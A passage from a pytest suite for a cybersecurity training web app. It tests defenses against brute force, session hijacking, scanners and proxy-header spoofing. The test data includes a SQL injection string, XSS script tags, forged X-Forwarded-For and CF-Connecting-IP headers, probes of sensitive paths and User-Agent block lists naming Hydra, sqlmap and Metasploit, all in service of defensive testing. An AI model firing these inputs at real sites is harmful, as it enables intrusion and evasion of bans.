    assert r_create.headers["Access-Control-Allow-Origin"] == "https://be-a-mastermind.onrender.com"
    data = r_create.get_json()
    assert data["ok"] is True
    assert data["ticket_number"].startswith("RBL-")
    assert data["email_sent"] is True
    assert len(sent_messages) == 2
    assert sent_messages[0]["To"] == "beamastermind.l4b@gmail.com"
    assert data["ticket_number"] in sent_messages[0]["Subject"]
    assert "priya@example.edu" in sent_messages[0].get_content()
    assert sent_messages[1]["To"] == "priya@example.edu"
    assert "Please wait" in sent_messages[1].get_content()

    # Lookup succeeds only with matching email
    r_lookup = c.get(f"/api/support-tickets/{data['ticket_number']}?email=priya@example.edu")
    assert r_lookup.status_code == 200 and r_lookup.get_json()["status"] == "Open"
    assert c.get(f"/api/support-tickets/{data['ticket_number']}?email=other@example.edu").status_code == 404


def test_support_ticket_api_https_webhook_relay(pclient, monkeypatch):
    c, app_mod = pclient
    monkeypatch.setenv("MAIL_WEBHOOK_URL", "https://script.google.com/macros/s/fake/exec")
    monkeypatch.setenv("MAIL_WEBHOOK_SECRET", "s3cr3t")
    captured = {}

    class FakeResp:
        status_code = 200
        headers = {"content-type": "application/json"}
        def json(self):
            return {"status": "success"}

    def fake_post(url, json=None, timeout=12, allow_redirects=True):
        captured["url"] = url
        captured["json"] = json
        return FakeResp()

    monkeypatch.setattr(app_mod.http_client, "post", fake_post)
    r = c.post(
        "/api/support-tickets",
        json={"full_name": "Rohan Das", "email": "rohan@example.com", "subject": "Hi", "message": "Testing webhook relay"},
    )
    assert r.status_code == 201
    res = r.get_json()
    assert res["email_sent"] is True and res["email_note"] == "sent_webhook"
    assert captured["json"]["secret"] == "s3cr3t"
    assert captured["json"]["visitor_email"] == "rohan@example.com"
    assert captured["json"]["admin_email"] == "beamastermind.l4b@gmail.com"
    assert res["ticket_number"] in captured["json"]["visitor_body"]


def test_academy_login_rate_limiting_and_bank_referer_block(pclient):
    c, app_mod = pclient
    app_mod._AUTH_FAILURES.clear()
    app_mod._REG_ATTEMPTS.clear()

    # 8 bad login attempts -> 9th is blocked with HTTP 429
    for idx in range(8):
        tok = extract_csrf(c.get("/login").data)
        r = c.post("/login", data={"username": "victim.user", "password": f"wrong{idx}", "csrf_token": tok})
        assert r.status_code == 200

    tok9 = extract_csrf(c.get("/login").data)
    r9 = c.post("/login", data={"username": "victim.user", "password": "wrong9", "csrf_token": tok9})
    assert r9.status_code == 429
    assert "Too many failed sign-in attempts" in r9.data.decode("utf-8")

    # Signed-in POST originating from /bank/* Referer must be rejected with 403
    login_student(c, app_mod=app_mod)
    prof_tok = extract_csrf(c.get("/profile").data)
    r_cross = c.post(
        "/profile",
        data={"action": "update_info", "full_name": "Hacked", "email": "x@x.com", "csrf_token": prof_tok},
        headers={"Referer": "https://rockbank-academy.onrender.com/bank/support"},
    )
    assert r_cross.status_code == 403


def test_session_hijacking_ua_mismatch_and_logout_replay_blocked(pclient):
    c, app_mod = pclient
    app_mod._AUTH_FAILURES.clear()

    # 1. Log in using Browser A User-Agent and capture valid session cookie
    ua_legit = "Mozilla/5.0 (Windows NT 10.0) LegitBrowser/1.0"
    tok = extract_csrf(c.get("/login", headers={"User-Agent": ua_legit}).data)
    r_login = c.post(
        "/login",
        data={"username": "student.demo", "password": app_mod.DEFAULT_STUDENT_PASS, "csrf_token": tok},
        headers={"User-Agent": ua_legit},
        follow_redirects=False,
    )
    assert r_login.status_code == 302
    assert c.get("/dashboard", headers={"User-Agent": ua_legit}).status_code == 200

    # Save cookie header to simulate stolen cookie replay
    stolen_cookie = None
    for sc in r_login.headers.getlist("Set-Cookie"):
        if sc.startswith("rockbank_platform_session="):
            stolen_cookie = sc.split(";", 1)[0].split("=", 1)[1]
    assert stolen_cookie

    # Replay stolen cookie from a different User-Agent -> blocked & server-side session revoked
    attacker = app_mod.app.test_client()
    attacker.set_cookie("rockbank_platform_session", stolen_cookie)
    r_hijack = attacker.get("/dashboard", headers={"User-Agent": "EvilAttackerBot/9.9"}, follow_redirects=False)
    assert r_hijack.status_code == 302 and "/login" in r_hijack.headers["Location"]

    # Even with original User-Agent, server-side revocation means stolen cookie is now dead
    r_after = c.get("/dashboard", headers={"User-Agent": ua_legit}, follow_redirects=False)
    assert r_after.status_code == 302 and "/login" in r_after.headers["Location"]

    # 2. Log in again -> logout -> replaying old cookie must be rejected even with identical User-Agent
    tok2 = extract_csrf(c.get("/login", headers={"User-Agent": ua_legit}).data)
    r_login2 = c.post(
        "/login",
        data={"username": "student.demo", "password": app_mod.DEFAULT_STUDENT_PASS, "csrf_token": tok2},
        headers={"User-Agent": ua_legit},
        follow_redirects=False,
    )
    cookie_before_logout = None
    for sc in r_login2.headers.getlist("Set-Cookie"):
        if sc.startswith("rockbank_platform_session="):
            cookie_before_logout = sc.split(";", 1)[0].split("=", 1)[1]
    logout_tok = extract_csrf(c.get("/dashboard", headers={"User-Agent": ua_legit}).data)
    c.post("/logout", data={"csrf_token": logout_tok}, headers={"User-Agent": ua_legit})

    replayer = app_mod.app.test_client()
    replayer.set_cookie("rockbank_platform_session", cookie_before_logout)
    r_replay = replayer.get("/dashboard", headers={"User-Agent": ua_legit}, follow_redirects=False)
    assert r_replay.status_code == 302 and "/login" in r_replay.headers["Location"]

    # 3. Log in across two sessions -> Log Out All Devices revokes both immediately
    c1 = app_mod.app.test_client()
    c2 = app_mod.app.test_client()
    t1 = extract_csrf(c1.get("/login", headers={"User-Agent": ua_legit}).data)
    c1.post("/login", data={"username": "student.demo", "password": app_mod.DEFAULT_STUDENT_PASS, "csrf_token": t1}, headers={"User-Agent": ua_legit})
    t2 = extract_csrf(c2.get("/login", headers={"User-Agent": ua_legit}).data)
    c2.post("/login", data={"username": "student.demo", "password": app_mod.DEFAULT_STUDENT_PASS, "csrf_token": t2}, headers={"User-Agent": ua_legit})
    assert c2.get("/dashboard", headers={"User-Agent": ua_legit}).status_code == 200

    all_tok = extract_csrf(c1.get("/profile", headers={"User-Agent": ua_legit}).data)
    c1.post("/profile/logout-all", data={"csrf_token": all_tok}, headers={"User-Agent": ua_legit})
    r_c2 = c2.get("/dashboard", headers={"User-Agent": ua_legit}, follow_redirects=False)
    assert r_c2.status_code == 302 and "/login" in r_c2.headers["Location"]


def test_session_idle_timeout_and_rolling_sid_rotation(pclient):
    c, app_mod = pclient
    app_mod._AUTH_FAILURES.clear()

    # 1. Log in and capture initial cookie
    r_login = login_student(c, app_mod=app_mod)
    assert r_login.status_code == 302
    old_cookie = None
    for sc in r_login.headers.getlist("Set-Cookie"):
        if sc.startswith("rockbank_platform_session="):
            old_cookie = sc.split(";", 1)[0].split("=", 1)[1]
    assert old_cookie

    # Simulate 11 minutes since created_ts while user is active (last_seen_ts fresh) -> triggers SID rotation
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        old_sid = conn.execute("SELECT sid FROM platform_sessions ORDER BY id DESC LIMIT 1").fetchone()[0]
        past_created = int(time.time()) - 660
        conn.execute("UPDATE platform_sessions SET created_ts = ? WHERE sid = ?", (past_created, old_sid))
        conn.commit()

    r_rot = c.get("/dashboard", follow_redirects=False)
    assert r_rot.status_code == 200
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        new_sid = conn.execute("SELECT sid FROM platform_sessions ORDER BY id DESC LIMIT 1").fetchone()[0]
    assert new_sid != old_sid

    # Older stolen cookie holding old_sid must now be rejected
    stale = app_mod.app.test_client()
    stale.set_cookie("rockbank_platform_session", old_cookie)
    r_stale = stale.get("/dashboard", follow_redirects=False)
    assert r_stale.status_code == 302 and "/login" in r_stale.headers["Location"]

    # 2. Simulate >15 minutes inactivity -> server revokes session and forces clean re-login
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        idle_ts = int(time.time()) - 950
        conn.execute("UPDATE platform_sessions SET last_seen_ts = ? WHERE sid = ?", (idle_ts, new_sid))
        conn.commit()

    r_idle = c.get("/dashboard", follow_redirects=False)
    assert r_idle.status_code == 302 and "/login" in r_idle.headers["Location"]
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        revoked = conn.execute("SELECT revoked FROM platform_sessions WHERE sid = ?", (new_sid,)).fetchone()[0]
    assert revoked == 1


def test_academy_blocks_hydra_scanners_and_sensitive_path_probes(pclient):
    c, app_mod = pclient
    app_mod._BANNED_IPS.clear()
    app_mod._SCAN_PROBES.clear()
    app_mod._SCAN_404.clear()
    app_mod._AUTH_FAILURES.clear()

    # 1. Attack tool User-Agent (Hydra / sqlmap / gobuster / ffuf) -> immediate 403 + IP ban
    r_hydra = c.get("/login", headers={"User-Agent": "THC-Hydra/9.5"})
    assert r_hydra.status_code == 403
    # Subsequent request even with normal Chrome UA from the banned IP stays blocked
    assert c.get("/login", headers={"User-Agent": "Mozilla/5.0 Chrome/125.0"}).status_code == 403
    # /health stays exempt for uptime monitors
    assert c.get("/health").status_code == 200

    # 2. Sensitive dotfiles / DB / config scans return generic 404 with zero leak, then auto-ban on 4th probe
    app_mod._BANNED_IPS.clear()
    app_mod._SCAN_PROBES.clear()
    for probe in ("/.env", "/.git/config", "/platform.db", "/wp-admin/install.php"):
        rp = c.get(probe, headers={"User-Agent": "Mozilla/5.0 Chrome/125.0"})
        assert rp.status_code == 404
        assert "SQLALCHEMY" not in rp.data.decode("utf-8") and "Traceback" not in rp.data.decode("utf-8")
    assert c.get("/login", headers={"User-Agent": "Mozilla/5.0 Chrome/125.0"}).status_code == 403

    # 3. Directory scan flood (20+ rapid 404s) triggers automatic IP ban
    app_mod._BANNED_IPS.clear()
    app_mod._SCAN_404.clear()
    for i in range(20):
        assert c.get(f"/nonexistent-dir-{i}", headers={"User-Agent": "Mozilla/5.0 Chrome/125.0"}).status_code == 404
    assert c.get("/login", headers={"User-Agent": "Mozilla/5.0 Chrome/125.0"}).status_code == 403


def test_academy_waf_blocks_acunetix_nessus_metasploit_scripts_and_payloads(pclient):
    c, app_mod = pclient
    for ua in ("Acunetix Web Vulnerability Scanner", "Nessus", "Metasploit/6.4", "python-requests/2.31.0"):
        app_mod._BANNED_IPS.clear()
        r = c.get("/login", headers={"User-Agent": ua})
        assert r.status_code == 403, f"Expected 403 for UA {ua}"
        assert c.get("/register", headers={"User-Agent": "Mozilla/5.0"}).status_code == 403

    # Spoofed Chrome UA sending SQLi/SSTI/XSS exploit payload in query string -> auto-banned
    app_mod._BANNED_IPS.clear()
    r_sqli = c.get("/leaderboard?sort=1' OR 1=1--", headers={"User-Agent": "Mozilla/5.0 Chrome/125.0"})
    assert r_sqli.status_code == 403
    assert c.get("/login", headers={"User-Agent": "Mozilla/5.0 Chrome/125.0"}).status_code == 403

    # Rejects easily cracked weak passwords (e.g. John/Hashcat wordlists) at registration
    app_mod._BANNED_IPS.clear()
    tok = extract_csrf(c.get("/register").data)
    r_weak = c.post("/register", data={
        "username": "weak.user",
        "full_name": "Weak User",
        "email": "weak@example.edu",
        "password": "password123",
        "accept_terms": "1",
        "csrf_token": tok,
    })
    assert r_weak.status_code == 200 and "too common" in r_weak.data.decode("utf-8")


def test_strict_security_headers_hsts_and_no_inline_scripts(pclient):
    c, _ = pclient
    r = c.get("/login", headers={"X-Forwarded-Proto": "https"})
    assert r.status_code == 200
    assert "max-age=31536000" in r.headers.get("Strict-Transport-Security", "")
    assert r.headers.get("Cross-Origin-Opener-Policy") == "same-origin"
    assert "camera=()" in r.headers.get("Permissions-Policy", "")
    csp = r.headers.get("Content-Security-Policy", "")
    assert "script-src 'self'" in csp and "frame-ancestors 'self'" in csp and "object-src 'none'" in csp


def test_instagram_posts_stories_friend_search_and_messages(pclient):
    c, app_mod = pclient
    # Create peer student maya.sec in fresh DB so @username search & DM work
    now_str = app_mod.utcnow()
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        cohort_id = conn.execute("SELECT id FROM cohorts ORDER BY id ASC LIMIT 1").fetchone()[0]
        conn.execute(
            "INSERT INTO platform_users (username, password_hash, full_name, email, role, cohort_id, is_active, auth_provider, created_at) "
            "VALUES (?, ?, ?, ?, 'student', ?, 1, 'local', ?)",
            ("maya.sec", app_mod.hash_password("Maya@StrongPass99!"), "Maya Sen", "maya@example.edu", cohort_id, now_str),
        )
        conn.commit()
    login_student(c, app_mod=app_mod)

    # 1. Reels route removed cleanly (404), while achievement feed & 24h stories load
    assert c.get("/reels").status_code == 404
    comm_html = c.get("/community").data.decode("utf-8")
    assert "ig-stories-bar" in comm_html
    assert "Watch Security Reels" not in comm_html
    assert "Inside the BE A MASTERMIND Range" in comm_html

    # 2. Search friend by @username in Community and Messages (leading @ supported!)
    search_html = c.get("/community?q=@maya").data.decode("utf-8")
    assert "@maya.sec" in search_html

    # 3. Create Achievement Post & 24h Streak Story (legacy kind='reel' normalizes to 'post')
    tok = extract_csrf(c.get("/community").data)
    r_post = c.post("/social/post", data={
        "kind": "post",
        "category": "Achievement",
        "title": "Cracked Weak JWT Signing Key",
        "caption": "Always use 256-bit secrets and forbid alg=none!",
        "card_theme": "gold",
        "lab_slug": "jwt_weakness",
        "csrf_token": tok,
    }, follow_redirects=True)
    assert r_post.status_code == 200 and "Cracked Weak JWT Signing Key" in r_post.data.decode("utf-8")

    r_story = c.post("/social/post", data={
        "kind": "story",
        "category": "Streak",
        "title": "Day 1 Milestone",
        "caption": "20/20 incoming!",
        "card_theme": "crimson",
        "csrf_token": extract_csrf(c.get("/community").data),
    }, follow_redirects=True)
    assert r_story.status_code == 200 and "Day 1 Milestone" in r_story.data.decode("utf-8")

    r_norm = c.post("/social/post", data={
        "kind": "reel",
        "category": "Achievement",
        "title": "XXE Milestone Unlocked",
        "caption": "Disabled resolve_entities cleanly!",
        "card_theme": "blue",
        "lab_slug": "xxe",
        "csrf_token": extract_csrf(c.get("/community").data),
    }, follow_redirects=True)
    assert r_norm.status_code == 200 and "XXE Milestone Unlocked" in r_norm.data.decode("utf-8")

    # 4. AJAX Like, Save, Comment + Profile Grid (no Reels tab)
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        post_id = conn.execute("SELECT id FROM social_posts WHERE title='Cracked Weak JWT Signing Key'").fetchone()[0]

    csrf_tok = extract_csrf(c.get("/community").data)
    r_like = c.post(f"/social/like/{post_id}", headers={"X-CSRF-Token": csrf_tok, "X-Requested-With": "fetch"})
    assert r_like.status_code == 200 and r_like.get_json() == {"ok": True, "liked": True, "count": 1}

    r_save = c.post(f"/social/save/{post_id}", headers={"X-CSRF-Token": csrf_tok, "X-Requested-With": "fetch"})
    assert r_save.status_code == 200 and r_save.get_json() == {"ok": True, "saved": True}

    r_cmt = c.post(f"/social/comment/{post_id}", data={
        "body": "Great writeup <script>alert(1)</script>!",
        "csrf_token": csrf_tok,
    }, follow_redirects=True)
    cmt_html = r_cmt.data.decode("utf-8")
    assert "Great writeup &lt;script&gt;alert(1)&lt;/script&gt;!" in cmt_html

    prof_html = c.get("/u/student.demo").data.decode("utf-8")
    assert "ig-grid-3" in prof_html and "Cracked Weak JWT Signing Key" in prof_html
    assert 'data-ig-tab="reels"' not in prof_html

    # 5. Enhanced Direct Messages: live @username search, quick replies, and You: preview
    dm_page = c.get("/messages/maya.sec")
    dm_html = dm_page.data.decode("utf-8")
    assert dm_page.status_code == 200
    assert "dm-thread-search" in dm_html and "data-dm-quick" in dm_html
    dm_tok = extract_csrf(dm_page.data)
    r_dm = c.post("/messages/maya.sec", data={
        "body": "Hey Maya, nice streak!",
        "csrf_token": dm_tok,
    }, follow_redirects=True)
    dm_after = r_dm.data.decode("utf-8")
    assert r_dm.status_code == 200 and "Hey Maya, nice streak!" in dm_after and "You: Hey Maya, nice streak!" in dm_after


def test_l7_flood_shield_ops_monitor_and_pg_pool(pclient, monkeypatch):
    import types
    import db_compat

    c, app_mod = pclient

    # 1. /health reports latency & pool stats safely; /ops fails closed without valid OPS_MONITOR_TOKEN
    r_h = c.get("/health")
    assert r_h.status_code == 200
    h_json = r_h.get_json()
    assert h_json["status"] == "ok" and "db_latency_ms" in h_json and "pool" in h_json
    assert c.get("/ops").status_code == 403

    monkeypatch.setenv("OPS_MONITOR_TOKEN", "ops-secret-token-2026")
    assert c.get("/ops?token=wrong").status_code == 403
    r_ops_html = c.get("/ops?token=ops-secret-token-2026")
    assert r_ops_html.status_code == 200 and "Founder Operations" in r_ops_html.data.decode("utf-8")
    r_ops_json = c.get("/ops?format=json", headers={"X-Ops-Token": "ops-secret-token-2026"})
    assert r_ops_json.status_code == 200 and r_ops_json.get_json()["counts"]["users"] >= 1

    # 2. Layer-7 HTTP Flood Shield throttles bursts (429), keeps /health & /static exempt, auto-bans on repeat & sends 1 cooldown alert
    alert_posts = []
    monkeypatch.setenv("HTTP_FLOOD_10S_MAX", "4")
    monkeypatch.setenv("OPS_ALERTS_IN_TESTS", "1")
    monkeypatch.setenv("OPS_ALERTS_SYNC", "1")
    monkeypatch.setenv("MAIL_WEBHOOK_URL", "https://script.google.com/macros/s/fake/exec")

    def fake_post(url, json=None, timeout=10, allow_redirects=True):
        alert_posts.append((url, json))
        return types.SimpleNamespace(status_code=200)

    monkeypatch.setattr(app_mod.http_client, "post", fake_post)

    # First 4 dynamic requests succeed; 5th, 6th throttle 429; 7th (3rd strike) triggers auto-ban 429 then subsequent hits return 403
    for _ in range(4):
        assert c.get("/login", environ_base={"REMOTE_ADDR": "198.51.100.77"}).status_code == 200
    r_429_1 = c.get("/login", environ_base={"REMOTE_ADDR": "198.51.100.77"})
    assert r_429_1.status_code == 429 and r_429_1.headers.get("Retry-After") == "60"
    assert c.get("/login", environ_base={"REMOTE_ADDR": "198.51.100.77"}).status_code == 429
    assert c.get("/login", environ_base={"REMOTE_ADDR": "198.51.100.77"}).status_code == 429
    assert c.get("/login", environ_base={"REMOTE_ADDR": "198.51.100.77"}).status_code == 403
    # Exempt routes (/health & /static) still work cleanly for uptime monitoring, with 24h static cache + gzip support
    assert c.get("/health", environ_base={"REMOTE_ADDR": "198.51.100.77"}).status_code == 200
    r_static = c.get("/static/bam-brand.png", environ_base={"REMOTE_ADDR": "198.51.100.77"})
    assert r_static.status_code == 200 and "max-age=86400" in (r_static.headers.get("Cache-Control") or "")
    r_gz = c.get("/login", headers={"Accept-Encoding": "gzip"}, environ_base={"REMOTE_ADDR": "198.51.100.88"})
    assert r_gz.status_code == 200 and r_gz.headers.get("Content-Encoding") == "gzip"
    # Security alert emails fire asynchronously once per alert kind (flood_throttle + flood_ban max)
    assert len(alert_posts) >= 1 and alert_posts[0][1]["alert_only"] is True

    # 3. Verify PgCompatConnection reuses idle pooled connections across teardown close() calls
    created_raw = []

    class FakeRawPg:
        closed = False
        broken = False
        rollbacks = 0

        def execute(self, sql, params=()):
            return types.SimpleNamespace(fetchone=lambda: {"id": 1}, fetchall=lambda: [], close=lambda: None)

        def commit(self):
            pass

        def rollback(self):
            self.rollbacks += 1

        def close(self):
            self.closed = True

    fake_psycopg = types.SimpleNamespace(
        connect=lambda dsn, row_factory=None, connect_timeout=5, options=None: created_raw.append(FakeRawPg()) or created_raw[-1],
        IntegrityError=RuntimeError,
    )
    fake_rows = types.SimpleNamespace(dict_row=object())
    monkeypatch.setitem(sys.modules, "psycopg", fake_psycopg)
    monkeypatch.setitem(sys.modules, "psycopg.rows", fake_rows)
    db_compat._PG_POOLS.clear()
    before_stats = db_compat.get_pool_stats()

    conn1 = db_compat.PgCompatConnection("postgresql://u:p@db.example.com/app")
    conn1.close()
    conn2 = db_compat.PgCompatConnection("postgresql://u:p@db.example.com/app")
    conn2.close()
    after_stats = db_compat.get_pool_stats()
    assert len(created_raw) == 1
    assert after_stats["reused"] >= before_stats["reused"] + 1
    assert created_raw[0].rollbacks >= 2


def test_virtual_waiting_room_queue_and_admission_pass(pclient, monkeypatch):
    c, app_mod = pclient

    # 1. Under saturated server slots (MAX_CONCURRENT_SLOTS=0), render skeleton spinner waiting room without DB/500 crash
    monkeypatch.setenv("MAX_CONCURRENT_SLOTS", "0")
    r_q = c.get("/labs")
    assert r_q.status_code == 200
    q_html = r_q.data.decode("utf-8")
    assert "TRAFFIC ADMISSION QUEUE" in q_html and "q-skeleton-grid" in q_html and "queue.js" in q_html
    assert "Retry-After" in r_q.headers

    # Extract ticket id and verify polling while saturated stays safely in queue (no open-redirect)
    m_tid = re.search(r'data-tid="([^"]+)"', q_html)
    assert m_tid is not None
    tid = m_tid.group(1)
    r_poll_wait = c.get(f"/api/queue/status?tid={tid}&next=https://evil.example/")
    assert r_poll_wait.status_code == 200
    wait_data = r_poll_wait.get_json()
    assert wait_data["ready"] is False and wait_data["position"] == 1

    # /health telemetry includes active_slots and queued_waiting safely
    h_json = c.get("/health").get_json()
    assert h_json["active_slots"] == 0 and h_json["queued_waiting"] >= 1

    # 2. As soon as capacity opens up, polling advances ticket -> issues signed bam_admit pass & redirects cleanly to /labs
    monkeypatch.setenv("MAX_CONCURRENT_SLOTS", "14")
    r_poll_go = c.get(f"/api/queue/status?tid={tid}&next=https://evil.example/")
    assert r_poll_go.status_code == 200
    go_data = r_poll_go.get_json()
    assert go_data["ready"] is True and go_data["redirect_to"] == "/dashboard"
    assert "bam_admit=" in " ".join(r_poll_go.headers.getlist("Set-Cookie"))
    assert app_mod._QUEUE_STATE["active"] == 0


def test_bug_bounty_audit_xff_spoof_email_takeover_and_ux_fixes(pclient):
    c, app_mod = pclient
    app_mod._AUTH_FAILURES.clear()
    app_mod._BANNED_IPS.clear()

    # 1. Rotating spoofed X-Forwarded-For leftmost IPs cannot bypass brute-force (429) or password-spray ban (403)
    for idx in range(14):
        tok = extract_csrf(c.get("/login", environ_base={"REMOTE_ADDR": "10.0.0.5"}, headers={"X-Forwarded-For": f"1.2.3.{idx}, 203.0.113.50"}).data)
        r_spray = c.post(
            "/login",
            data={"username": f"spray_user_{idx}", "password": f"WrongPass{idx}!", "csrf_token": tok},
            environ_base={"REMOTE_ADDR": "10.0.0.5"},
            headers={"X-Forwarded-For": f"1.2.3.{idx}, 203.0.113.50"},
        )
    assert r_spray.status_code == 403
    r_banned = c.get("/login", environ_base={"REMOTE_ADDR": "10.0.0.5"}, headers={"X-Forwarded-For": "9.9.9.9, 203.0.113.50"})
    assert r_banned.status_code == 403
    app_mod._AUTH_FAILURES.clear()
    app_mod._BANNED_IPS.clear()

    # 2. Logged-out fetch on /social/like/1 returns 401 JSON cleanly instead of redirecting HTML
    r_unauth_fetch = c.post("/social/like/1", headers={"X-Requested-With": "fetch", "X-CSRF-Token": app_mod.get_csrf_token() if False else ""})
    # Without session cookie CSRF fails 400 or after getting login CSRF token returns 401 auth_required JSON
    tok_anon = extract_csrf(c.get("/login").data)
    r_401 = c.post("/social/like/1", headers={"X-Requested-With": "fetch", "X-CSRF-Token": tok_anon})
    assert r_401.status_code == 401 and r_401.get_json()["error"] == "auth_required"

    # 3. Registration rejects duplicate email and case-insensitive duplicate username
    tok_reg = extract_csrf(c.get("/register").data)
    r_dup_u = c.post("/register", data={
        "username": "Student.Demo", "full_name": "Dup User",
        "email": "fresh@example.edu", "password": "StrongPass@123", "csrf_token": tok_reg,
    })
    assert b"already registered" in r_dup_u.data
    r_dup_e = c.post("/register", data={
        "username": "alice_sec", "full_name": "Alice",
        "email": "STUDENT.DEMO@rockbank.local", "password": "StrongPass@123", "csrf_token": tok_reg,
    })
    assert b"already exists" in r_dup_e.data

    # Register valid second user Alice
    r_ok = c.post("/register", data={
        "username": "alice_sec", "full_name": "Alice Sec",
        "email": "alice@example.edu", "password": "StrongPass@123", "accept_terms": "1", "csrf_token": tok_reg,
    })
    assert r_ok.status_code == 302
    assert c.get("/terms").status_code == 200

    # 4. Login as Alice -> reject email takeover onto student.demo's email, reject weak password on change_password, case-insensitive /u/ & /messages/
    assert login_student(c, username="alice_sec", password="StrongPass@123").status_code == 302
    assert c.get("/u/Student.Demo").status_code == 200
    assert c.get("/messages/Student.Demo").status_code == 200

    p_tok = extract_csrf(c.get("/profile").data)
    r_email_clash = c.post("/profile", data={
        "action": "update_info", "full_name": "Alice Sec",
        "email": "student.demo@rockbank.local", "csrf_token": p_tok,
    }, follow_redirects=True)
    assert b"already registered to another account" in r_email_clash.data

    r_weak_pw = c.post("/profile", data={
        "action": "change_password", "current_password": "StrongPass@123",
        "new_password": "password", "csrf_token": p_tok,
    }, follow_redirects=True)
    assert b"too common" in r_weak_pw.data

    # 5. Self-hosted Cyber Masala .woff2 font bundle serves cleanly under /static/fonts/ (strict CSP safe)
    r_css = c.get("/static/css/platform.css")
    assert r_css.status_code == 200 and b"/static/fonts/philosopher-700-i.woff2" in r_css.data
    for fname in ("audiowide-400.woff2", "chakra-petch-700-i.woff2", "cormorant-garamond-700-i.woff2", "oxanium-800.woff2", "sora-400.woff2"):
        assert c.get(f"/static/fonts/{fname}").status_code == 200

    # 6. Chrome DevTools /.well-known probes and /search XSS queries must NEVER false-ban legitimate students
    app_mod._BANNED_IPS.clear()
    app_mod._SCAN_PROBES.clear()
    app_mod._SCAN_404.clear()
    for _ in range(8):
        assert c.get("/.well-known/appspecific/com.chrome.devtools.json").status_code == 404
    assert c.get("/search?q=<script>union+select").status_code == 200
    assert c.get("/community?q=<script>").status_code == 200
    assert c.get("/messages?q=<script>").status_code == 200
    assert c.get("/certificate").status_code == 200
    assert c.get("/dashboard").status_code == 200
    assert "TryHackMe" not in app_mod.profile.__doc__ if app_mod.profile.__doc__ else True
    r_upd = c.post("/profile", data={
        "action": "update_info", "full_name": "Alice Sec",
        "email": "alice@example.edu", "bio": "Cyber Range Pro", "csrf_token": p_tok,
    }, follow_redirects=True)
    assert b"TryHackMe" not in r_upd.data

    # 7. Cloudflare + Render multi-hop proxy unwrapping: banning a scanner behind Cloudflare BOM PoP must NEVER ban legitimate visitors sharing that PoP
    app_mod._BANNED_IPS.clear()
    app_mod._SCAN_PROBES.clear()
    c_bot = app_mod.app.test_client()
    r_bot = c_bot.get(
        "/login",
        environ_base={"REMOTE_ADDR": "10.0.0.5"},
        headers={
            "X-Forwarded-For": "198.51.100.77, 172.71.0.5",
            "CF-Connecting-IP": "198.51.100.77",
            "CF-RAY": "deadbeef1234-BOM",
            "User-Agent": "python-requests/2.31.0",
        },
    )
    assert r_bot.status_code == 403
    assert "198.51.100.77" in app_mod._BANNED_IPS and "172.71.0.5" not in app_mod._BANNED_IPS
    r_legit_same_pop = c.get(
        "/certificate",
        environ_base={"REMOTE_ADDR": "10.0.0.5"},
        headers={
            "X-Forwarded-For": "203.0.113.88, 172.71.0.5",
            "CF-Connecting-IP": "203.0.113.88",
            "CF-RAY": "deadbeef5678-BOM",
        },
    )
    assert r_legit_same_pop.status_code == 200

    # Spoofed CF-Connecting-IP from a non-Cloudflare client IP is ignored (cannot evade ban)
    app_mod._BANNED_IPS.clear()
    r_direct_scan = c.get(
        "/login",
        environ_base={"REMOTE_ADDR": "10.0.0.5"},
        headers={
            "X-Forwarded-For": "203.0.113.50",
            "CF-Connecting-IP": "1.2.3.4",
            "CF-RAY": "fake-ray",
            "User-Agent": "sqlmap/1.8",
        },
    )
    assert r_direct_scan.status_code == 403 and "203.0.113.50" in app_mod._BANNED_IPS
    r_direct_evade = c.get(
        "/login",
        environ_base={"REMOTE_ADDR": "10.0.0.5"},
        headers={"X-Forwarded-For": "203.0.113.50", "CF-Connecting-IP": "9.9.9.9", "CF-RAY": "fake-ray"},
    )
    assert r_direct_evade.status_code == 403

    # 8. AI & multi-search-engine discovery endpoints (llms.txt, sitemap.xml, robots.txt, IndexNow key) + search crawler UAs allowed cleanly
    app_mod._BANNED_IPS.clear()
    for ep, expected in (
        ("/robots.txt", b"OAI-SearchBot"),
        ("/sitemap.xml", b"rockbank-academy.onrender.com"),
        ("/llms.txt", b"Arnab Halder"),
        (f"/{app_mod._INDEXNOW_KEY}.txt", app_mod._INDEXNOW_KEY.encode()),
    ):
        r_seo = c_bot.get(ep)
        assert r_seo.status_code == 200 and expected in r_seo.data
    for bot_ua in ("OAI-SearchBot/1.0", "ClaudeBot/1.0", "Bingbot/2.0", "DuckDuckBot/1.0", "Bravebot/1.0"):
        assert c_bot.get("/login", headers={"User-Agent": bot_ua}).status_code == 200
    r_home = c_bot.get("/")
    assert r_home.status_code == 200 and b"Arnab Halder" in r_home.data and b"Authorized Local" not in r_home.data


def test_forgot_password_report_export_and_delete_account(pclient, monkeypatch):
    c, app_mod = pclient
    sent_emails = []

    def fake_send_transactional_email(to_email, subject, body_text, audit_subject="", audit_body=""):
        sent_emails.append({
            "to_email": to_email,
            "subject": subject,
            "visitor_body": body_text,
            "audit_subject": audit_subject,
            "admin_body": audit_body,
        })
        return True

    monkeypatch.setattr(app_mod, "_send_transactional_email", fake_send_transactional_email)

    # Register a fresh student account
    r_reg_page = c.get("/register")
    assert r_reg_page.status_code == 200
    tok = extract_csrf(r_reg_page.data)
    r_reg = c.post(
        "/register",
        data={
            "username": "resetuser",
            "full_name": "Reset Test Student",
            "email": "resetuser@example.org",
            "password": "OldStrongPassword#2026",
            "accept_terms": "1",
            "csrf_token": tok,
        },
        follow_redirects=False,
    )
    assert r_reg.status_code == 302
    assert login_student(c, "resetuser", "OldStrongPassword#2026", app_mod).status_code == 302

    # 1. Pentest Report Export (.md) works for authenticated student and blocks unauthenticated access
    r_rep = c.get("/report/export")
    assert r_rep.status_code == 200
    assert "text/markdown" in (r_rep.headers.get("Content-Type") or "")
    assert "BE-A-MASTERMIND-Pentest-Report-" in (r_rep.headers.get("Content-Disposition") or "")
    assert b"resetuser" in r_rep.data and b"0 / 62" in r_rep.data

    # Perform forgot/reset password from a separate unauthenticated client so we also prove prior sessions revoke
    with app_mod.app.test_client() as c_fp:
        assert c_fp.get("/report/export", follow_redirects=False).status_code == 302

        # 2. Forgot password sends reset link ONLY to visitor_body, never to admin_body
        r_fp_page = c_fp.get("/forgot-password")
        assert r_fp_page.status_code == 200
        tok_fp = extract_csrf(r_fp_page.data)
        r_fp = c_fp.post(
